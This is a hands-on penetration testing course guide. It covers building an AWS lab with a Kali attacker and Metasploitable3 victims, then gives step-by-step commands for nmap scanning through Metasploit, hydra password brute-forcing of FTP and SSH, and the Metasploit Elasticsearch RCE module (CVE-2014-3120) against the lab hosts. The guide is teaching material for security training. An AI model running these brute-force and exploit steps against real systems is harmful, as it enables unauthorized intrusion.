# 4 Hour single class version
1. Build your lab or watch
1. Do your non-technical labs using browser & Google sheet input.
1. Do your technical labs using the setup below right after class ends
1. Ask questions if you have problems

## Build Lab
  You will need an AWS account and a credit card on file with Amazon.
	You will incur $1-2 per hour while the machines are on.
        ** Read Clean up or pay forever. **
	These resources are updated and changed regularly.
	MACH VERSION: 20220715.1

## 12 minute video walk-thru of lab setup https://vimeo.com/731196164

### AWS account
*	To build your AWS account consider using a non-work, disposable email address and valid credit card.
*	You cannot use a one-time use email address.
*	https://portal.aws.amazon.com/billing/signup#/start/email

### Choose a region
*	When deploying this solution, you should perform all of the steps in the same AWS region. 
*	In order track costs this lab should not be a region where you perform actual cloud business.
*	If for some reason you must use a AWS business account, consider a sub account.
### Run this test:
*	https://cloudpingtest.com/aws
*	This will determine your closest regions.
*       Let it run the test 2 times, click stop that, sort by Max
*	>200 ms is going to slow your lab down.
*	Record your top 4 region names
### Cloudshell
*	CloudShell is only available in some regions. (thanks K)
*	Use this page to find the closest location that matches your cloudping
*	https://docs.aws.amazon.com/general/latest/gr/cloudshell.html
* 	Choose a region close to your geographic location to deploy the solution. 
* 	In the AWS Console, the region you have selected is shown in the top right.

### Create SSH keypair

1. Follow the steps [here](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/create-key-pairs.html#having-ec2-create-your-key-pair) 
1. https://console.aws.amazon.com/ec2/v2/#KeyPairs
1. This is used to create an SSH key pair for connecting to machines in advanced lab setups.
1. Name your key 'pentestlab' and append today's date, Example 'pentestlab19991231'
1. Copy the name to text editor
1. Windows users = .ppk, everyone else .pem
1. The key will automatically download - save it for later use.

### Copy 3 AMIs
* Copy 1 attacker and 2 victim machine AMIs (total of 3)

The attacker instance is a Kali Linux VM, which is based on Debian Linux. The victims are virtual machines derived from the [Metasploitable3](https://github.com/rapid7/metasploitable3) project. 

Dean Bushmiller is hosting public AMIs in the us-east-1 region in AWS, which you will need to copy into your own AWS account in order to use with this solution.

1. Login to the AWS Console with your AWS account credentials
2. In the top navigation, to the right of the search bar, click the "shell" icon to launch CloudShell (it will take a few moments to initialize the environment)
3. Run the following command to copy the public AMI's into your account. If you use an text editor without line wrap this will BREAK. (see 1ataTime)

*     `aws ec2 copy-image --name kali-linux --source-image-id ami-0e0c5931cfadd2102 --source-region us-east-1 && aws ec2 copy-image --name metasploitable3-linux --source-image-id ami-0b186198cc048aa9d --source-region us-east-1 && aws ec2 copy-image --name metasploitable3-windows --source-image-id ami-0e3153815a2b50c67 --source-region us-east-1`

4. Copy the OUTPUT of 3 names to local text file
**Important: Each command will output an _ImageId_.  YOUR ImageId is NOT the original ImageId. You need to copy these 3 NAMES to a local text file and keep them for the deployment steps below.**
* Skip to WAIT

#### 1ataTime 
* ONLY IF YOUR COMMAND BROKE ABOVE
*     `aws ec2 copy-image --name kali-linux --source-image-id ami-0e0c5931cfadd2102 --source-region us-east-1`

*     `aws ec2 copy-image --name metasploitable3-linux --source-image-id ami-0b186198cc048aa9d --source-region us-east-1`

*     `aws ec2 copy-image --name metasploitable3-windows --source-image-id ami-0e3153815a2b50c67 --source-region us-east-1`

**Important: Each command will output an _ImageId_.  YOUR ImageId is NOT the original ImageId. You need to copy these 3  NAMES to a local text file and keep them for the deployment steps below.**

#### WAIT
** You must wait 10 minutes for images to complete copy before next step **

## IAC Deployment:

This solution is provided as a CloudFormation template in YAML format. The template can be used to deploy the solution the CloudFormation console within AWS.

1. Login to the AWS Console
2. Go to the CloudFormation service
3. Click Create Stack > With New Resources (standard)
4. Give the stack a name and append today's date, Example 'pentestlab19991231' 
5. For template source, https://ceh-v11-20220609.s3.amazonaws.com/20220715-LAB-Pentest/pentestlab.yml
  _This may be turned off until class time_
6. For step 2 fill in the parameters (see reference below)
7. For step 3 it is not necessary to Configure stack options (Next)
8. For step 4 scroll to bottom: you must CHECK I acknowledge that AWS CloudFormation might create IAM resources.
9. Create stack

### Parameter Reference
(from your text file)
- AttackerAMIId: The AMI ID of the attacker image created above
- LinuxVictimAMIId: The AMI ID of the Linux victim image created above
- WindowsVictimAMIId: The AMI ID of the Windows victim image created above
- SSHKeyPair: An SSH keypair created in the EC2 console for use with this solution.
- PublicIpAddress: Your public IP address.
> > (This address can be acquired by searching https://whatismyipaddress.com/ . Note: must be an IPv4 address)

### Next Steps

It will take several minutes for the resources to be created, but once it has completed you will have the following resources created in your account:

- 1 VPC with a public subnet (10.0.0.0/24)
- 1 Kali Linux attacker instance (Public IP: generated on launch, Private IP: 10.0.0.4)
- 1 Linux victim instance (10.0.0.10)
- 1 Windows victim instance (10.0.0.21)
- 1 Guacamole HTML5 console (10.0.0.5)

## Watch the video on configuration https://vimeo.com/767687771
### Connecting using Apache Guacamole
- https://guacamole.apache.org/
- Clientless remote desktop gateway. It supports standard protocols like VNC, RDP, and SSH.There are no plugins or client software required.
- You need to build connections:
- Because the AWS firewall rules limit access to Guacamole to your IP address only and this is a non-production lab and they are turned off when you are not doing your lab - it is reasonable to put the username and passwords in this document. Change the rules = no security = BAD idea.
- Do not use these credentials below in any attack. Only use them for configuration.
- One minor security issue: When you first connect to guacamole you must accept browser "Certificate is not valid" This is reasonable in non-production environment. You local security policy may not allow exception so you may need to do this on a personal asset.

##### Connection Credentials
If it is not specified here - skip it
* 1st connection (required)
	* Name: kali
	* Protocol: RDP
	* Max Connections: 1
	* Max Connections: 1
	* Skip down to: PARAMETERS | Network
	* Hostname: 10.0.0.4
	* Port: 3390
	* Authentication
	* Username: kali
	* Password: kali

* 2nd connection (Optional)
	* Name: VIC-NIX
	* Protocol: SSH
	* Max Connections: 1
	* Max Connections: 1
	* Skip down to: PARAMETERS | Network
	* Hostname: 10.0.0.10
	* Port: 22
	* Authentication
	* Username: vagrant
	* Password: vagrant

* 3rd connection (Optional)
	* Name: VIC-WIN
	* Protocol: RDP
	* Max Connections: 1
	* Max Connections: 1
	* Skip down to: PARAMETERS | Network
	* Hostname: 10.0.0.21
	* Port: 3389
	* Authentication
	* Username: vagrant
	* Password: vagrant
	* Security mode: RDP encryption

## Cleaning Up
* When you are done using the solution, you will want to tear down the resources you built in order to prevent unwanted costs in your AWS account.

### You will CONTINUALLY incur charges from AWS if you DO NOT clean up
* Stopping instance will REDUCE charges and allow you to do the lab on your own.

2 phases:
- CloudFormation phase
1. Go to AWS CloudFormation console, https://console.aws.amazon.com/cloudformation/home
2. Select the stack you built previously and click Delete. 
3. This will delete all resources for the solution (except the three copied AMIs; see below)

- AMI phase
To delete the copied AMIs:
1. Go to the EC2 Console > AMIs
2. Find the three AMIs that were created earlier with the copy commands and deregister them
3. After deregistering the AMIs, go to Snapshots in the EC2 Console
4. There will be three snapshots associated with the deleted AMIs that you can delete

At this point, your account is clear of all resources created by this solution.

# Labs for single 4 hour session
## Reconnaissance 
* Capture user information to build user list
* As we go populate artifact sheet https://docs.google.com/spreadsheets/d/1YprfmzROSUkqpAfGRdNfcSO8mM0FarOXRJ6gg8rVGdg/
## Recon of website expsec.us
* Collect social media or public data
* think of all the ways admins build user logins - populate user list on sheet
* think of all ways to make a bad password, or login use to populate password list


## Load Kali 
* Load user list into Kali with wget https://ceh-v11-20220609.s3.amazonaws.com/expsecusers.txt
* cat expsecusers.txt 
## Load password list into Kali
* https://www.kali.org/tools/seclists/
## Scan, Collect & Document what services are we running on victims?
* Victim IP addresses: 10.0.0.10 & 10.0.0.21 (2)
* Using Metasploit and Nmap together as a scanner

* IN KALI
* 	@ $
* 		bash
* this is an insecure shortcut for production systems
* 		sudo -i
* 	@ root
* 		msfconsole
* 	@ msf6>
* 		db_nmap -sS -A 10.0.0.10-21
* 		services
* Document
* IN Artifact repository Manually (google sheet/ YOUR copy and paste)
* 	Copy output to Vulnerabilities 1 tab (still unconfirmed)
* https://docs.google.com/spreadsheets/d/1PMK589QX5tC9KAMsuoTnR2uVhEVh8830xJNC0N0zdyM/edit?usp=sharing
* 	Reformat
* IN KALI
* 	@ msf6>
* 		exit
* !!!done!!!
### Upload large password lists & expsec possible user list
* IN KALI
* 	@ root
* 		apt -y install seclists
* 		seclists -h
* Upload expsec possible user list & custom password list
* Shortcut: I put cleaned expsec (this takes planning & process)
* User list on AWS S3
* ` Using wget & moving into correct directory
* IN KALI
* 	@ root
* 		wget https://ceh-v11-20220609.s3.amazonaws.com/expsecusers.txt
* 		mv expsecusers.txt /usr/share/seclists/Usernames/
* 		wget https://ceh-v11-20220609.s3.amazonaws.com/expsec-passwords.txt
* 		mv expsec-passwords.txt /usr/share/seclists/Passwords/
* !!!done!!!	
### Password Guessing against 2 targets running FTP & SSH
* Using hydra
* From Scan: Port 21 & 22 are open on .10 & .21
* From seclist we have multiple list (one real short, one fake because the lab can't take 122 hrs)
* make 2 target lists by echoing data into a file
* IN KALI
* 	@ root
* 		echo '10.0.0.10:21' >> targetsFTP.txt
* 		echo '10.0.0.21:21' >> targetsFTP.txt
* 		echo '10.0.0.10:22' >> targetsSSH.txt && echo '10.0.0.21:22' >> targetsSSH.txt	
* verify your file contents
* 		cat targetsFTP.txt
* 		cat targetsSSH.txt
* verify if you are in /usr/share/seclist (see 2 target files above)
* 		ls
* execute password attack
* 		hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/expsec-passwords.txt -M targetsFTP.txt ftp	
* 		hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/expsec-passwords.txt -M targetsSSH.txt ssh		
* Who do we get?
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* 	Copy output to Vulnerabilities 1 tab (still unconfirmed)
* 	Reformat
* !!!done!!!	
### Vulnerability search: for three found
* 	ProFTPD 1.3.5
* 	Oracle Glassfish Application Server
* 	wap-wsp / port 9200
* 	(for last one google: what is wap-wsp / port 9200)
* Research using both:
* 	https://nvd.nist.gov/vuln/search
* 	https://www.exploit-db.com/
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* Pretend you have all three of these in your organization
* Which is worse and why?
* !!!done!!!
### Exploit
* We have SSH so we can do anything. But we are not.
* Start a SSH instance and escalate priv.
* IN KALI
* 	@ root
* 		ssh 10.0.0.21 -l boba_fett
* 	Supply password from your Artifact's sheet
* 		CTRL Z
* You now have a remote shell on the windows victim ( it will NOT act like your Kali terminal)
* What you can do depends on microsoft administrator skills.
* 	
* Exploit port 9200
* IN KALI
* 	@ msf6>
* 	? what services have we captured
* 		services
* 	? use exploit (CVE-2014-3120)
* I am not giving you the settings for set ( you must think and apply what you have learned)
* 		use exploit/multi/elasticsearch/script_mvel_rce
* 		set RHOST
* 		set LHOST
* 		set RPORT
* 		set LPORT 4444
* normally we set PAYLOAD but we are trying to verify exploit only
* 		run
* returned message: Exploit completed, but no session was created.
* !!!done!!!
## Repeat this 300 times and you have a full penetration test.
# SHUT DOWN ALL MACHINES IF YOU WANT TO KEEP PAYING AND RESTART LAB
# DELETE CLOUD FORMATION & DETELE AMI'S TO STOP PAYING
